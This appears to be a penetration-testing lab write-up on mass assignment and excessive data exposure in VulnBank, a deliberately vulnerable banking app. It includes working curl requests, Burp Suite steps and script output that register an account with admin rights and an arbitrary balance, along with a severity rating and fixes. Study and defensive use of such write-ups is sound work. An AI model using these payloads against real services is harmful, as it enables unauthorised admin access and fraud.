# Day 06 — Mass Assignment & Excessive Data Exposure

**Target:** `https://vulnbank.org` (hosted Commando-X/vuln-bank)
**Date:** 2026-12-12
**Class:** Mass Assignment — OWASP **API6:2023** / **A08:2021**, CWE-915 ·
Excessive Data Exposure (BOPLA) — **API3:2023**, CWE-213
**Tracker items:** #10 (mass assignment — privilege escalation), #12 (excessive data exposure)

---

## Summary

The `/register` endpoint takes the JSON you submit and writes those fields
directly onto the new user record. Registration is only meant to accept a
username and password, but it also accepts **`is_admin`** and **`balance`** — so
anyone can sign up as an **administrator** with **any balance they choose**, in a
single unauthenticated request.

I confirmed this with accounts I created myself, and compared against a normal
signup so the difference is unambiguous.

---

## Why this matters (plain terms)

"Mass assignment" is when code takes a whole blob of user input and assigns every
field in it to a database object — trusting the client to only send the fields it
*should*. The safe pattern is an allow-list: "from this request, read exactly
`username` and `password`, ignore everything else." VulnBank instead loops over
whatever you send. So the request that's supposed to make a normal customer can
quietly also set the "is this person an admin?" flag and the account balance.

---

## Finding A — Register directly as admin (item #10)

A normal signup stores three fields; adding `is_admin` and `balance` to the same
request stores those too:

```bash
# normal signup
curl -s -X POST https://vulnbank.org/register -H 'Content-Type: application/json' \
  -d '{"username":"normal_x","password":"Testpass123!"}'
# -> fields_registered: ["username","password","account_number"], is_admin:false, balance:1000

# injected signup
curl -s -X POST https://vulnbank.org/register -H 'Content-Type: application/json' \
  -d '{"username":"admin_x","password":"Testpass123!","is_admin":true,"balance":1000000}'
```
```json
{
  "debug_data": {
    "account_number": "7279144722",
    "balance": 1000000.0,
    "fields_registered": ["username","password","account_number","is_admin","balance"],
    "is_admin": true,
    "user_id": 11382
  },
  "message": "Registration successful! Proceed to login", "status": "success"
}
```

The injected values **persist** — logging in afterwards returns `isAdmin: true`,
and the issued JWT itself carries `is_admin:true` in its payload:

```bash
curl -s -X POST https://vulnbank.org/login -H 'Content-Type: application/json' \
  -d '{"username":"admin_x","password":"Testpass123!"}'
# -> "isAdmin": true   (and the JWT payload decodes to {"user_id":11382,...,"is_admin":true})
```

Reading the user back confirms it's stored server-side, not just echoed:

```json
{ "user": { "account_number":"7279144722", "balance":1000000.0,
            "id":11382, "is_admin":true, "username":"admin_x" } }
```

## Finding B — Arbitrary balance (money creation)

The same request set `balance` to `1000000`. An attacker can mint themselves any
balance at signup, with no transfer, deposit, or funding step — straight
integrity failure on the core asset the app manages (money).

## Finding C — Excessive data exposure / BOPLA (item #12)

The user and auth responses hand back fields a client never needs:

- `GET /api/v3/user/<id>` returns `is_admin` and `balance` for a user object.
- `/login` and `/register` return a `debug_data` / `debug_info` block
  (`is_admin`, `account_number`, `user_id`, even the raw submitted password).

Exposing `is_admin` is what makes the mass-assignment flag worth targeting in the
first place, and it lets an attacker spot which accounts are admins.

## Negative result (scoping the bug honestly)

Not every endpoint is vulnerable — `/update_bio` **correctly ignores** injected
fields. Sending `{"bio":"hi","balance":5000000,"is_admin":true}` updated only the
bio; balance stayed `1000` and `is_admin` stayed `false`. So the mass-assignment
flaw is specific to **registration**, not a blanket app-wide issue. Worth saying
plainly rather than over-claiming.

---

## Reproduce with the script

[`scripts/mass_assign.py`](scripts/mass_assign.py) registers a normal account and
an injected one, then reads both back and compares:

```bash
python3 scripts/mass_assign.py --base https://vulnbank.org
```
```
[1] normal registration (username + password only)
  register HTTP 200 | fields stored: ['username', 'password', 'account_number']
      -> is_admin=False  balance=1000.0

[2] injected registration (also sends is_admin:true, balance:1000000)
  register HTTP 200 | fields stored: ['username', 'password', 'account_number', 'is_admin', 'balance']
      -> is_admin=True  balance=1000000.0

RESULT: VULNERABLE - mass assignment let a normal signup become admin
```

---

## Reproduce in Burp Suite

1. **Capture a signup.** Submit the register form through Burp and find
   `POST /register` in **Proxy → HTTP history**.
2. **Send to Repeater.**
3. **Inject extra fields.** Add them to the JSON body next to username/password:
   ```json
   {"username":"admin_x","password":"Testpass123!","is_admin":true,"balance":1000000}
   ```
   *Send* → the `debug_data.fields_registered` list now includes `is_admin` and
   `balance`.
4. **Confirm it stuck.** Log in as that user, then
   `GET /api/v3/user/<id>` in Repeater → `"is_admin": true`, `"balance": 1000000`.
   A normal signup would show `false` / `1000`.

> Compare against `/update_bio` (send `balance`/`is_admin` there) — it correctly
> ignores them, which is how you show the flaw is specific to registration.

## Impact & severity

| | |
|---|---|
| **Confidentiality** | High — admin role grants access to all customer data |
| **Integrity** | High — self-grant admin, set arbitrary balance |
| **Availability** | High — admin controls (suspend/delete accounts) become reachable |
| **Privilege needed** | Low — anyone who can hit the signup form |

**CVSS 3.1:** `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` → **8.8 (High)**

This is effectively full application compromise: one signup request yields an
admin account. I did **not** exercise the admin endpoints (create/approve/delete)
against the shared host — see ROE below — but the role is granted, which is the
whole severity.

---

## Fix

- Bind registration to an explicit allow-list: read only `username` and
  `password` from the request; never spread client JSON onto the model.
- Set `is_admin` and `balance` server-side only (defaults: `false`, `0` / opening
  balance), never from request input. Admin promotion must be its own
  authenticated, authorized action.
- Strip `is_admin` and internal fields from user/auth responses, and remove the
  `debug_data` / `debug_info` blocks entirely.

---

## Notes / ROE

- All accounts here were registered by me on the shared host. A few now carry
  `is_admin:true` as a by-product of proving the bug, but I did **not** use any
  admin capability (no creating/approving/deleting, no touching other accounts).
  Exercising admin endpoints is reserved for a local instance.
- Card-limit / exchange-rate mass assignment (tracker #11) is deferred to Day 13,
  where virtual cards are set up and tested.
